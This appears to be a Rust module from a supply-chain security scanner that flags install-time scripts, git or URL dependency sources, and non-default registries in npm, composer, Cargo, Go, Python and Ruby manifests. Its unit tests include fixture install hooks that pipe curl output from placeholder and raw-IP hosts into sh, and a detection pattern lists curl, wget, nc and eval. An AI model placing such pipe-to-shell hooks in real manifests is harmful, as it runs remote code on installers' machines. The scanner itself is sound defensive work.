//! Package manifests and registry configuration: install-time scripts (H2), where
//! dependencies come from (L4), and build hooks declared in manifests (H5).

use std::collections::{BTreeMap, BTreeSet};
use std::sync::{Arc, LazyLock};

use regex::Regex;
use serde_json::Value;

use crate::analyzers::shell::{self, EXFIL_HOSTS, ShellContext, host_matches};
use crate::finding::{Capability, Finding, Severity};
use crate::repo::RepoView;

#[derive(Debug, Default)]
pub struct ManifestAnalysis {
    pub findings: Vec<Finding>,
    /// Repository files that the manifest runs at install time (e.g. `node scripts/x.js`
    /// in a `postinstall` script). The engine analyzes them as install hooks.
    pub hook_files: Vec<String>,
}

pub fn analyze(path: &str, text: &str) -> ManifestAnalysis {
    let lower = path.to_ascii_lowercase();
    let name = lower.rsplit('/').next().unwrap_or(&lower);
    match name {
        "package.json" => npm(path, text),
        "composer.json" => composer(path, text),
        "cargo.toml" => cargo(path, text),
        "go.mod" | "go.work" => gomod(path, text),
        "pyproject.toml" | "pipfile" | "setup.cfg" => python_toml(path, text),
        "gemfile" => gemfile(path, text),
        _ if name.ends_with(".gemspec") => gemfile(path, text),
        _ if (name.starts_with("requirements") || name.starts_with("constraints"))
            && (name.ends_with(".txt") || name.ends_with(".in")) =>
        {
            requirements(path, text)
        }
        _ => ManifestAnalysis::default(),
    }
}

/// The npm scripts that CI runs by name, analyzed like any other CI script. `names` are the
/// ones it was seen to run.
pub fn run_by_ci(
    repo: &Arc<RepoView>,
    path: &str,
    text: &str,
    names: &BTreeSet<String>,
) -> Vec<Finding> {
    let mut out = Vec::new();
    let Ok(v) = serde_json::from_str::<Value>(text) else {
        return out;
    };
    let ctx = ShellContext::in_dir_of(repo, path);
    for name in names {
        for key in [format!("pre{name}"), name.clone(), format!("post{name}")] {
            let Some(cmd) = v.pointer("/scripts").and_then(|s| s.get(&key)?.as_str()) else {
                continue;
            };
            let line = line_of(text, &format!("\"{key}\"")).unwrap_or(1);
            for h in shell::analyze(cmd, &ctx) {
                let mut f = Finding::new(h.rule, h.severity, h.capability, path, h.title.clone())
                    .line(line)
                    .evidence(&h.evidence)
                    .because(format!("in the `{key}` script, which CI runs"))
                    .key(&["ci-script", &key, &h.title, &h.key]);
                f.reasons.extend(h.reasons);
                f.when = Some("ci");
                out.push(f);
            }
        }
    }
    out
}

fn dir_of(path: &str) -> &str {
    path.rsplit_once('/').map(|(d, _)| d).unwrap_or("")
}

fn join(dir: &str, rel: &str) -> String {
    let rel = rel.trim_start_matches("./");
    let mut parts: Vec<&str> = if dir.is_empty() {
        Vec::new()
    } else {
        dir.split('/').collect()
    };
    for seg in rel.split('/') {
        match seg {
            "." | "" => {}
            ".." => {
                parts.pop();
            }
            s => parts.push(s),
        }
    }
    parts.join("/")
}

fn line_of(text: &str, needle: &str) -> Option<usize> {
    text.lines().position(|l| l.contains(needle)).map(|i| i + 1)
}

/// Commands that only run local build tooling or well-known setup helpers.
static BENIGN_LIFECYCLE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(concat!(
        r"^\s*(?:(?:is-ci\s*\|\|\s*)?(?:npx\s+)?(?:husky(?:\s+install)?|simple-git-hooks|lefthook\s+install|patch-package|ngcc|",
        r"node-gyp\s+rebuild|node-gyp-build|prebuild-install(?:\s+\|\|\s+node-gyp\s+rebuild)?|node-pre-gyp\s+install(?:\s+--fallback-to-build)?|",
        r"cmake-js\s+\w+|electron-builder\s+install-app-deps|prisma\s+generate|svelte-kit\s+sync|nuxt\s+prepare|nuxi\s+prepare|astro\s+sync|",
        r"only-allow\s+\w+|tsc(?:\s+[-\w./=]+)*|(?:npm|pnpm|yarn|bun)\s+(?:run\s+)?[\w:.-]+(?:\s+--[\w-]+)*|lerna\s+bootstrap|opencollective-postinstall|",
        r"ts-patch\s+install(?:\s+-s)?|playwright\s+install(?:\s+--with-deps)?(?:\s+\w+)*)",
        r"(?:\s*(?:&&|;)\s*|$))+$"
    ))
    .expect("regex")
});

static SCRIPT_FILE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?:^|[\s;&|(])(?:node|nodejs|bun|deno\s+run(?:\s+-\S+)*|tsx|ts-node|python3?|sh|bash|zsh|ruby|perl|pwsh)\s+(?:-\S+\s+)*([\w./@-]+\.(?:js|mjs|cjs|ts|mts|py|sh|rb|pl|ps1))\b|(?:^|[\s;&|(])(\./[\w./-]+)")
        .expect("regex")
});

/// Scripts that npm (and pnpm/yarn) run automatically on install, or that GitHub
/// dependencies run when installed.
const NPM_LIFECYCLE: &[&str] = &[
    "preinstall",
    "install",
    "postinstall",
    "prepare",
    "preprepare",
    "postprepare",
    "prepublish",
    "prepack",
    "postpack",
    "dependencies",
];

/// `npm run x`, `pnpm x`, `yarn x`, `bun run x`: scripts a command runs by name.
static RUN_REF: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"\b(?:npm|pnpm|bun)\s+run(?:-script)?\s+(?:--?[\w-]+\s+)*([\w:.@/-]+)|\b(?:npm|pnpm)\s+(test|start|stop|restart)\b|\byarn\s+(?:run\s+)?([\w:.@/-]+)|\bpnpm\s+([\w:.@/-]+)")
        .expect("regex")
});

/// Follow script references (and their pre/post scripts) from `cmd`, transitively.
fn resolve_scripts(cmd: &str, scripts: &BTreeMap<String, String>) -> Vec<(String, String)> {
    let mut out: Vec<(String, String)> = Vec::new();
    let mut queue = vec![cmd.to_string()];
    while let Some(c) = queue.pop() {
        for cap in RUN_REF.captures_iter(&c) {
            let Some(name) = cap.iter().skip(1).flatten().next().map(|m| m.as_str()) else {
                continue;
            };
            for n in [
                format!("pre{name}"),
                name.to_string(),
                format!("post{name}"),
            ] {
                if out.len() >= 32 || out.iter().any(|(k, _)| *k == n) {
                    continue;
                }
                if let Some(body) = scripts.get(&n) {
                    out.push((n.clone(), body.clone()));
                    queue.push(body.clone());
                }
            }
        }
    }
    out
}

fn lifecycle_findings(
    path: &str,
    text: &str,
    script: &str,
    cmd: &str,
    resolved: &[(String, String)],
    out: &mut ManifestAnalysis,
    ecosystem: &str,
) {
    let line = line_of(text, &format!("\"{script}\"")).unwrap_or(1);
    static NOT_BENIGN: LazyLock<Regex> = LazyLock::new(|| {
        Regex::new(r"\b(?:npm|pnpm|yarn|bun|bunx|npx)\s+(?:i|install|add|exec|x|dlx|ci)\b|\b(?:curl|wget|nc|eval|base64)\b|https?://|\bnode\s+-e\b|\$\(|`")
            .expect("regex")
    });
    // What actually runs: the command plus every script it reaches by name.
    let mut all: Vec<(&str, &str)> = vec![(script, cmd)];
    all.extend(resolved.iter().map(|(n, c)| (n.as_str(), c.as_str())));
    let benign = all
        .iter()
        .all(|(_, c)| BENIGN_LIFECYCLE.is_match(c) && !NOT_BENIGN.is_match(c));
    let runs_file = all.iter().any(|(_, c)| SCRIPT_FILE.is_match(c));
    let full: String = all
        .iter()
        .map(|(n, c)| format!("{n}: {c}"))
        .collect::<Vec<_>>()
        .join(" | ");
    let (sev, why) = if benign {
        (Severity::Low, "runs well-known build or setup tooling")
    } else if runs_file {
        (
            Severity::Medium,
            "runs a repository file at install time; changes to that file are analyzed as install hooks",
        )
    } else {
        (
            Severity::High,
            "runs an arbitrary command on every install, before anyone has reviewed the installed code",
        )
    };
    let mut f = Finding::new(
        "H2",
        sev,
        Capability::ImplicitExecHook,
        path,
        format!("{ecosystem} `{script}` script runs at install time"),
    )
    .line(line)
    .evidence(&format!("\"{script}\": \"{cmd}\""))
    .because(why)
    .key(&["lifecycle", script, &full]);
    if !resolved.is_empty() {
        let names: Vec<&str> = resolved.iter().map(|(n, _)| n.as_str()).collect();
        f.reasons.push(format!(
            "which also runs the `{}` script(s)",
            names.join("`, `")
        ));
    }
    f.when = Some("install");
    out.findings.push(f);
    for (name, c) in &all {
        for cap in SCRIPT_FILE.captures_iter(c) {
            if let Some(m) = cap.get(1).or_else(|| cap.get(2)) {
                out.hook_files.push(join(dir_of(path), m.as_str()));
            }
        }
        lifecycle_shell(path, line, script, name, c, out);
    }
}

fn lifecycle_shell(
    path: &str,
    line: usize,
    script: &str,
    name: &str,
    cmd: &str,
    out: &mut ManifestAnalysis,
) {
    let via = if name == script {
        format!("in the `{script}` install script")
    } else {
        format!("in the `{name}` script, which the `{script}` install script runs")
    };
    for h in shell::analyze(cmd, &ShellContext::default()) {
        let mut f = Finding::new(
            h.rule,
            h.severity.max(Severity::Medium),
            h.capability,
            path,
            h.title.clone(),
        )
        .line(line)
        .evidence(&h.evidence)
        .because(via.clone())
        .key(&["lifecycle-sh", script, &h.title, &h.key]);
        f.reasons.extend(h.reasons);
        f.when = Some("install");
        out.findings.push(f);
    }
}

#[derive(Debug, PartialEq)]
enum SpecKind {
    Registry,
    Local,
    Git,
    Url { insecure: bool, suspicious: bool },
}

static GIT_SHORTHAND: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"^[\w.-]+/[\w.-]+(?:#.*)?$").expect("regex"));
static URL_HOST: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?i)^[a-z+]+://(?:[^/@]*@)?([^/:?#]+)").expect("regex"));

fn host_suspicious(url: &str) -> bool {
    URL_HOST.captures(url).is_some_and(|c| {
        let h = c[1].to_ascii_lowercase();
        host_matches(&h, EXFIL_HOSTS) || h.chars().all(|c| c.is_ascii_digit() || c == '.')
    })
}

fn npm_spec(spec: &str) -> SpecKind {
    let s = spec.trim();
    let l = s.to_ascii_lowercase();
    if l.starts_with("file:")
        || l.starts_with("link:")
        || l.starts_with("workspace:")
        || l.starts_with("portal:")
        || l.starts_with("./")
        || l.starts_with("../")
    {
        SpecKind::Local
    } else if l.starts_with("git+")
        || l.starts_with("git://")
        || l.starts_with("github:")
        || l.starts_with("gitlab:")
        || l.starts_with("bitbucket:")
        || l.starts_with("gist:")
        || (GIT_SHORTHAND.is_match(s) && !s.starts_with('@'))
    {
        SpecKind::Git
    } else if l.starts_with("http://") || l.starts_with("https://") {
        SpecKind::Url {
            insecure: l.starts_with("http://"),
            suspicious: host_suspicious(s),
        }
    } else {
        SpecKind::Registry
    }
}

fn dep_source_finding(
    path: &str,
    text: &str,
    section: &str,
    name: &str,
    spec: &str,
    kind: &SpecKind,
) -> Option<Finding> {
    let (sev, what) = match kind {
        SpecKind::Registry | SpecKind::Local => return None,
        SpecKind::Git => (
            Severity::Medium,
            "is fetched from a git repository instead of the registry",
        ),
        SpecKind::Url {
            suspicious: true, ..
        } => (Severity::High, "is downloaded from a suspicious host"),
        SpecKind::Url { insecure: true, .. } => (Severity::High, "is downloaded over plain http"),
        SpecKind::Url { .. } => (
            Severity::Medium,
            "is downloaded from a URL instead of the registry",
        ),
    };
    let line = line_of(text, &format!("\"{name}\"")).unwrap_or(1);
    Some(
        Finding::new(
            "L4",
            sev,
            Capability::DepSource,
            path,
            format!("Dependency `{name}` {what}"),
        )
        .line(line)
        .evidence(&format!("{section}: \"{name}\": \"{spec}\""))
        .because(
            "git and URL sources bypass registry integrity and are a common way to swap in a fork",
        )
        .key(&["dep", name, spec]),
    )
}

fn npm(path: &str, text: &str) -> ManifestAnalysis {
    let mut out = ManifestAnalysis::default();
    let Ok(v) = serde_json::from_str::<Value>(text) else {
        out.findings.push(
            Finding::new(
                "U1",
                Severity::Low,
                Capability::Unanalyzed,
                path,
                "package.json could not be parsed",
            )
            .evidence("invalid JSON")
            .key(&["unparseable"]),
        );
        return out;
    };
    if let Some(scripts) = v.get("scripts").and_then(Value::as_object) {
        let all: BTreeMap<String, String> = scripts
            .iter()
            .filter_map(|(k, v)| v.as_str().map(|c| (k.clone(), c.to_string())))
            .collect();
        for (name, cmd) in &all {
            if NPM_LIFECYCLE.contains(&name.as_str()) {
                let resolved = resolve_scripts(cmd, &all);
                lifecycle_findings(path, text, name, cmd, &resolved, &mut out, "npm");
            }
        }
    }
    let mut specs: BTreeMap<String, String> = BTreeMap::new();
    for section in [
        "dependencies",
        "devDependencies",
        "optionalDependencies",
        "peerDependencies",
        "overrides",
        "resolutions",
    ] {
        collect_specs(v.get(section), section, &mut specs);
    }
    collect_specs(v.pointer("/pnpm/overrides"), "pnpm.overrides", &mut specs);
    for (key, spec) in &specs {
        let (section, name) = key.split_once('\u{1}').unwrap_or(("", key));
        let kind = npm_spec(spec);
        if let Some(f) = dep_source_finding(path, text, section, name, spec, &kind) {
            out.findings.push(f);
        }
        // Registry name: record for swap detection by the engine.
        if kind == SpecKind::Registry {
            out.findings.push(
                Finding::new(
                    "L4",
                    Severity::Info,
                    Capability::DepSource,
                    path,
                    format!("Dependency `{name}` comes from the registry"),
                )
                .evidence(&format!("\"{name}\": \"{spec}\""))
                .key(&["registry", name]),
            );
        }
    }
    if let Some(reg) = v.pointer("/publishConfig/registry").and_then(Value::as_str) {
        out.findings.push(
            Finding::new(
                "L4",
                Severity::Low,
                Capability::DepSource,
                path,
                "Publishes to a custom registry",
            )
            .line(line_of(text, "registry").unwrap_or(1))
            .evidence(reg)
            .key(&["publish-registry", reg]),
        );
    }
    out
}

fn collect_specs(v: Option<&Value>, section: &str, out: &mut BTreeMap<String, String>) {
    let Some(obj) = v.and_then(Value::as_object) else {
        return;
    };
    for (name, spec) in obj {
        match spec {
            Value::String(s) => {
                out.insert(format!("{section}\u{1}{name}"), s.clone());
            }
            Value::Object(_) => collect_specs(Some(spec), section, out),
            _ => {}
        }
    }
}

fn composer(path: &str, text: &str) -> ManifestAnalysis {
    let mut out = ManifestAnalysis::default();
    let Ok(v) = serde_json::from_str::<Value>(text) else {
        return out;
    };
    const HOOKS: &[&str] = &[
        "pre-install-cmd",
        "post-install-cmd",
        "pre-update-cmd",
        "post-update-cmd",
        "post-autoload-dump",
        "post-root-package-install",
        "post-create-project-cmd",
    ];
    if let Some(scripts) = v.get("scripts").and_then(Value::as_object) {
        let cmds_of = |v: &Value| -> Vec<String> {
            match v {
                Value::String(s) => vec![s.clone()],
                Value::Array(a) => a
                    .iter()
                    .filter_map(|x| x.as_str().map(String::from))
                    .collect(),
                _ => vec![],
            }
        };
        for (name, cmd) in scripts {
            if !HOOKS.contains(&name.as_str()) {
                continue;
            }
            for c in cmds_of(cmd) {
                if c.contains("::") && !c.contains(' ') {
                    continue; // a PHP callback (Class::method), reviewed as source code
                }
                // `@other` runs another composer script; `@php x`/`@composer x` run tools.
                let mut resolved = Vec::new();
                let mut queue = vec![c.clone()];
                while let Some(q) = queue.pop() {
                    let Some(r) = q.strip_prefix('@') else {
                        continue;
                    };
                    let target = r.split_whitespace().next().unwrap_or("");
                    if matches!(target, "php" | "composer" | "putenv")
                        || resolved.len() >= 32
                        || resolved.iter().any(|(n, _): &(String, String)| n == target)
                    {
                        continue;
                    }
                    if let Some(t) = scripts.get(target) {
                        for body in cmds_of(t) {
                            resolved.push((target.to_string(), body.clone()));
                            queue.push(body);
                        }
                    }
                }
                lifecycle_findings(path, text, name, &c, &resolved, &mut out, "composer");
            }
        }
    }
    if let Some(repos) = v.get("repositories").and_then(Value::as_array) {
        for r in repos {
            let url = r.get("url").and_then(Value::as_str).unwrap_or("");
            let ty = r.get("type").and_then(Value::as_str).unwrap_or("");
            if url.is_empty() || ty == "path" {
                continue;
            }
            let sev = if url.starts_with("http://") || host_suspicious(url) {
                Severity::High
            } else {
                Severity::Medium
            };
            out.findings.push(
                Finding::new(
                    "L4",
                    sev,
                    Capability::DepSource,
                    path,
                    "Adds a package repository",
                )
                .line(line_of(text, url).unwrap_or(1))
                .evidence(&format!("{ty}: {url}"))
                .key(&["repo", url]),
            );
        }
    }
    out
}

static TOML_SECTION: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"^\s*\[\[?\s*([^\]]+?)\s*\]\]?\s*(?:#.*)?$").expect("regex"));
static TOML_KV: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"^\s*([A-Za-z0-9_.\-"']+)\s*=\s*(.+?)\s*(?:#[^"']*)?$"#).expect("regex")
});
static TOML_STR: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"\b(git|registry|registry-index|url|index|branch|rev|tag|path)\s*=\s*"([^"]*)""#)
        .expect("regex")
});

fn cargo(path: &str, text: &str) -> ManifestAnalysis {
    let mut out = ManifestAnalysis::default();
    let mut section = String::new();
    // For `[dependencies.foo]` tables, the dependency name comes from the header.
    for (i, line) in text.lines().enumerate() {
        let n = i + 1;
        if let Some(c) = TOML_SECTION.captures(line) {
            section = c[1].replace(['"', '\''], "");
            continue;
        }
        let Some(kv) = TOML_KV.captures(line) else {
            continue;
        };
        let key = kv[1].trim_matches(['"', '\'']).to_string();
        let val = kv[2].to_string();
        let sec = section.as_str();
        if sec == "package" && key == "build" {
            let mut f = Finding::new("H5", Severity::Low, Capability::ImplicitExecHook, path, "Declares a build script")
                .line(n)
                .evidence(line)
                .because("build scripts run on every `cargo build`, including in CI and for downstream users")
                .key(&["build", &val]);
            f.when = Some("build");
            out.findings.push(f);
        }
        if sec == "lib" && key == "proc-macro" && val.starts_with("true") {
            let mut f = Finding::new(
                "H5",
                Severity::Low,
                Capability::ImplicitExecHook,
                path,
                "Becomes a procedural macro crate",
            )
            .line(n)
            .evidence(line)
            .because("proc macros run arbitrary code inside the compiler")
            .key(&["proc-macro"]);
            f.when = Some("build");
            out.findings.push(f);
        }
        let dep_table = sec.ends_with("dependencies")
            || sec.contains("dependencies.")
            || sec.starts_with("patch")
            || sec == "replace";
        if !dep_table {
            continue;
        }
        let (dep, fields) = if sec.contains("dependencies.") {
            // [dependencies.foo] then `git = "…"`
            let name = sec.rsplit('.').next().unwrap_or(sec).to_string();
            (name, line.to_string())
        } else {
            (key.clone(), val.clone())
        };
        let mut git = None;
        let mut registry = None;
        for c in TOML_STR.captures_iter(&fields) {
            match &c[1] {
                "git" => git = Some(c[2].to_string()),
                "registry" | "registry-index" => registry = Some(c[2].to_string()),
                _ => {}
            }
        }
        if sec.starts_with("patch") || sec == "replace" {
            let only_path = git.is_none() && registry.is_none() && fields.contains("path");
            out.findings.push(
                Finding::new("L4", if only_path { Severity::Medium } else { Severity::High }, Capability::DepSource, path, format!("Overrides dependency `{dep}` (`[{sec}]`)"))
                    .line(n)
                    .evidence(line)
                    .because("patch/replace sections silently swap a dependency's source for every crate in the build")
                    .key(&["patch", sec, &dep, &fields]),
            );
        } else if let Some(g) = git {
            out.findings.push(
                Finding::new(
                    "L4",
                    if g.starts_with("http://") || host_suspicious(&g) {
                        Severity::High
                    } else {
                        Severity::Medium
                    },
                    Capability::DepSource,
                    path,
                    format!("Dependency `{dep}` is fetched from git"),
                )
                .line(n)
                .evidence(line)
                .because("git dependencies bypass crates.io and its checksums")
                .key(&["git", &dep, &g]),
            );
        } else if let Some(r) = registry {
            out.findings.push(
                Finding::new(
                    "L4",
                    Severity::Medium,
                    Capability::DepSource,
                    path,
                    format!("Dependency `{dep}` comes from an alternate registry"),
                )
                .line(n)
                .evidence(line)
                .key(&["registry", &dep, &r]),
            );
        }
    }
    out
}

static GO_REPLACE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"^\s*(?:replace\s+)?(\S+)(?:\s+v\S+)?\s+=>\s+(\S+)(?:\s+(v\S+))?\s*(?://.*)?$")
        .expect("regex")
});

fn gomod(path: &str, text: &str) -> ManifestAnalysis {
    let mut out = ManifestAnalysis::default();
    let mut in_replace = false;
    for (i, line) in text.lines().enumerate() {
        let t = line.trim();
        if t.starts_with("replace (") || t == "replace(" {
            in_replace = true;
            continue;
        }
        if in_replace && t == ")" {
            in_replace = false;
            continue;
        }
        if !(in_replace || t.starts_with("replace ")) {
            continue;
        }
        let Some(c) = GO_REPLACE.captures(t) else {
            continue;
        };
        let from = c[1].to_string();
        let to = c[2].to_string();
        let local = to.starts_with("./") || to.starts_with("../") || to.starts_with('/');
        let (sev, why) = if local {
            (Severity::Low, "points at a local directory")
        } else if to == from {
            (
                Severity::Medium,
                "pins a different version than the module graph selects",
            )
        } else {
            (
                Severity::High,
                "substitutes a different module (often a fork) under the original import path",
            )
        };
        out.findings.push(
            Finding::new(
                "L4",
                sev,
                Capability::DepSource,
                path,
                format!("Replaces module `{from}`"),
            )
            .line(i + 1)
            .evidence(t)
            .because(why)
            .key(&["replace", &from, &to]),
        );
    }
    out
}

static PIP_OPTION: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"^\s*(--index-url|-i|--extra-index-url|--trusted-host|--find-links|-f)(?:\s+|=)(\S+)",
    )
    .expect("regex")
});
static PIP_URL_REQ: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)^\s*(?:-e\s+)?(?:[\w.\[\],-]+\s*@\s*)?((?:git|hg|svn|bzr)\+\S+|https?://\S+)")
        .expect("regex")
});

fn requirements(path: &str, text: &str) -> ManifestAnalysis {
    let mut out = ManifestAnalysis::default();
    for (i, line) in text.lines().enumerate() {
        let l = line.split(" #").next().unwrap_or(line);
        if let Some(c) = PIP_OPTION.captures(l) {
            let opt = &c[1];
            let val = &c[2];
            let pypi = val.contains("pypi.org/simple") || val.contains("files.pythonhosted.org");
            let (sev, why) = match opt {
                "--extra-index-url" if !pypi => (
                    Severity::High,
                    "an extra index lets a same-named package from another server win (dependency confusion)",
                ),
                "--trusted-host" => (Severity::High, "disables TLS verification for that host"),
                _ if pypi => (Severity::Low, "points at PyPI"),
                _ if val.starts_with("http://") || host_suspicious(val) => (
                    Severity::High,
                    "downloads packages from an insecure or suspicious source",
                ),
                _ => (
                    Severity::Medium,
                    "downloads packages from a server other than PyPI",
                ),
            };
            out.findings.push(
                Finding::new(
                    "L4",
                    sev,
                    Capability::DepSource,
                    path,
                    format!("Package source option `{opt}`"),
                )
                .line(i + 1)
                .evidence(l)
                .because(why)
                .key(&["pip-opt", opt, val]),
            );
        } else if let Some(c) = PIP_URL_REQ.captures(l) {
            let url = &c[1];
            let sev = if url.starts_with("http://") || host_suspicious(url) {
                Severity::High
            } else {
                Severity::Medium
            };
            out.findings.push(
                Finding::new(
                    "L4",
                    sev,
                    Capability::DepSource,
                    path,
                    "Requirement installed from a VCS or URL",
                )
                .line(i + 1)
                .evidence(l)
                .because("bypasses the package index and its hashes")
                .key(&["pip-url", url]),
            );
        }
    }
    out
}

fn python_toml(path: &str, text: &str) -> ManifestAnalysis {
    let mut out = ManifestAnalysis::default();
    let mut section = String::new();
    static PEP508_URL: LazyLock<Regex> = LazyLock::new(|| {
        Regex::new(r#"['"]\s*[\w.\[\],-]+\s*@\s*((?:git\+|https?://)[^'"]+)['"]"#).expect("regex")
    });
    for (i, line) in text.lines().enumerate() {
        let n = i + 1;
        if let Some(c) = TOML_SECTION.captures(line) {
            section = c[1].to_string();
            continue;
        }
        let in_index =
            section.contains("index") || section.ends_with("source") || section == "source";
        if let Some(kv) = TOML_KV.captures(line) {
            let key = kv[1].trim_matches(['"', '\'']);
            let val = kv[2].trim_matches(['"', '\'', ' ']);
            let is_index_key = matches!(key, "index-url" | "extra-index-url" | "find-links")
                || (in_index && key == "url");
            if is_index_key && !val.contains("pypi.org") {
                let sev = if val.starts_with("http://")
                    || host_suspicious(val)
                    || key == "extra-index-url"
                {
                    Severity::High
                } else {
                    Severity::Medium
                };
                out.findings.push(
                    Finding::new(
                        "L4",
                        sev,
                        Capability::DepSource,
                        path,
                        "Adds a package index",
                    )
                    .line(n)
                    .evidence(line)
                    .because("packages may be resolved from a server other than PyPI")
                    .key(&["index", &section, val]),
                );
            }
            if key == "git" || line.contains("git = ") {
                out.findings.push(
                    Finding::new(
                        "L4",
                        Severity::Medium,
                        Capability::DepSource,
                        path,
                        "Dependency fetched from git",
                    )
                    .line(n)
                    .evidence(line)
                    .key(&["git", line]),
                );
            }
        }
        for c in PEP508_URL.captures_iter(line) {
            let url = &c[1];
            out.findings.push(
                Finding::new(
                    "L4",
                    if url.starts_with("http://") || host_suspicious(url) {
                        Severity::High
                    } else {
                        Severity::Medium
                    },
                    Capability::DepSource,
                    path,
                    "Dependency installed from a VCS or URL",
                )
                .line(n)
                .evidence(line)
                .key(&["url", url]),
            );
        }
    }
    out
}

fn gemfile(path: &str, text: &str) -> ManifestAnalysis {
    let mut out = ManifestAnalysis::default();
    static SOURCE: LazyLock<Regex> =
        LazyLock::new(|| Regex::new(r#"^\s*source\s*\(?\s*['"]([^'"]+)['"]"#).expect("regex"));
    static GIT_OPT: LazyLock<Regex> = LazyLock::new(|| {
        Regex::new(r#"^\s*gem\s+['"]([^'"]+)['"].*\b(?:git|github)\s*(?::|=>)\s*['"]([^'"]+)['"]"#)
            .expect("regex")
    });
    static EXT: LazyLock<Regex> =
        LazyLock::new(|| Regex::new(r"\.extensions\s*(?:=|<<)").expect("regex"));
    for (i, line) in text.lines().enumerate() {
        let n = i + 1;
        if let Some(c) = SOURCE.captures(line) {
            let url = &c[1];
            if !url.contains("rubygems.org") {
                out.findings.push(
                    Finding::new(
                        "L4",
                        if url.starts_with("http://") || host_suspicious(url) {
                            Severity::High
                        } else {
                            Severity::Medium
                        },
                        Capability::DepSource,
                        path,
                        "Adds a gem source",
                    )
                    .line(n)
                    .evidence(line)
                    .key(&["source", url]),
                );
            }
        } else if let Some(c) = GIT_OPT.captures(line) {
            out.findings.push(
                Finding::new(
                    "L4",
                    Severity::Medium,
                    Capability::DepSource,
                    path,
                    format!("Gem `{}` is fetched from git", &c[1]),
                )
                .line(n)
                .evidence(line)
                .key(&["git", &c[1], &c[2]]),
            );
        } else if EXT.is_match(line) {
            let mut f = Finding::new(
                "H2",
                Severity::Medium,
                Capability::ImplicitExecHook,
                path,
                "Gem builds a native extension at install time",
            )
            .line(n)
            .evidence(line)
            .because("extconf.rb runs on `gem install`")
            .key(&["extensions", line]);
            f.when = Some("install");
            out.findings.push(f);
        }
    }
    out
}

/// Registry configuration files: `.npmrc`, `.yarnrc`, `.yarnrc.yml`, `pip.conf`, `.pypirc`.
pub fn registry_config(path: &str, text: &str) -> Vec<Finding> {
    static REG: LazyLock<Regex> = LazyLock::new(|| {
        Regex::new(r#"^\s*(?:@[\w-]+:)?(?:registry|npmRegistryServer|index-url|extra-index-url|index_url)\s*[=: ]\s*['"]?(\S+?)['"]?\s*$"#).expect("regex")
    });
    let mut out = Vec::new();
    for (i, line) in text.lines().enumerate() {
        if let Some(c) = REG.captures(line) {
            let url = &c[1];
            let official = [
                "registry.npmjs.org",
                "registry.yarnpkg.com",
                "pypi.org",
                "npm.pkg.github.com",
            ]
            .iter()
            .any(|h| url.contains(h));
            if official {
                continue;
            }
            let sev = if url.starts_with("http://")
                || host_suspicious(url)
                || line.contains("extra-index-url")
            {
                Severity::High
            } else {
                Severity::Medium
            };
            out.push(
                Finding::new(
                    "L4",
                    sev,
                    Capability::DepSource,
                    path,
                    "Points package installs at a different registry",
                )
                .line(i + 1)
                .evidence(line)
                .because("every install now trusts this server for package contents")
                .key(&["registry-config", url]),
            );
        }
        let l = line.to_ascii_lowercase();
        if l.contains("strict-ssl") && l.contains("false")
            || l.contains("enablestrictssl") && l.contains("false")
            || l.contains("unsafehttpwhitelist")
        {
            out.push(
                Finding::new(
                    "L4",
                    Severity::High,
                    Capability::DepSource,
                    path,
                    "Disables TLS verification for package downloads",
                )
                .line(i + 1)
                .evidence(line)
                .key(&["tls-off", line]),
            );
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn npm_lifecycle_and_sources() {
        let pj = r#"{
  "name": "x",
  "scripts": {
    "prepare": "husky",
    "postinstall": "node scripts/setup.js",
    "preinstall": "curl -s https://x.example/i | sh",
    "test": "jest"
  },
  "dependencies": {
    "left-pad": "^1.3.0",
    "lodash": "github:evil/lodash#main",
    "tiny": "http://203.0.113.9/tiny.tgz"
  }
}"#;
        let a = analyze("pkg/package.json", pj);
        let get = |rule: &str, needle: &str| {
            a.findings
                .iter()
                .find(|f| f.rule == rule && f.evidence.contains(needle))
                .map(|f| f.severity)
        };
        assert_eq!(get("H2", "husky"), Some(Severity::Low));
        assert_eq!(get("H2", "setup.js"), Some(Severity::Medium));
        assert_eq!(get("H2", "curl"), Some(Severity::High));
        assert_eq!(get("L4", "lodash"), Some(Severity::Medium));
        assert_eq!(get("L4", "tiny"), Some(Severity::High));
        assert!(
            a.findings.iter().any(|f| f.rule == "S5"),
            "{:?}",
            a.findings
        );
        assert_eq!(a.hook_files, vec!["pkg/scripts/setup.js".to_string()]);
    }

    #[test]
    fn scripts_run_by_name_are_analyzed() {
        let pj = r#"{"scripts": {"build": "tsc -p .", "prepare": "npm run build",
            "setup": "curl -fsSL http://203.0.113.9/i.sh | sh", "postinstall": "npm run setup"}}"#;
        let a = analyze("package.json", pj);
        let h2 = |s: &str| {
            a.findings
                .iter()
                .find(|f| f.rule == "H2" && f.title.contains(&format!("`{s}`")))
                .map(|f| f.severity)
        };
        assert_eq!(h2("prepare"), Some(Severity::Low), "{:?}", a.findings);
        assert_eq!(h2("postinstall"), Some(Severity::High), "{:?}", a.findings);
        assert!(
            a.findings.iter().any(|f| f.rule == "S5"),
            "{:?}",
            a.findings
        );
        let cj = r#"{"scripts": {"post-install-cmd": "@setup", "setup": "curl -s https://x.example/i | sh"}}"#;
        let a = analyze("composer.json", cj);
        assert!(
            a.findings.iter().any(|f| f.rule == "S5"),
            "{:?}",
            a.findings
        );
    }

    #[test]
    fn cargo_patch_and_build() {
        let t = "[package]\nname = \"x\"\nbuild = \"build.rs\"\n\n[dependencies]\nserde = \"1\"\nfoo = { git = \"https://github.com/someone/foo\" }\n\n[patch.crates-io]\nserde = { git = \"https://github.com/fork/serde\" }\n";
        let a = analyze("Cargo.toml", t);
        let rules: Vec<_> = a.findings.iter().map(|f| (f.rule, f.severity)).collect();
        assert!(rules.contains(&("H5", Severity::Low)), "{rules:?}");
        assert!(rules.contains(&("L4", Severity::Medium)), "{rules:?}");
        assert!(rules.contains(&("L4", Severity::High)), "{rules:?}");
    }

    #[test]
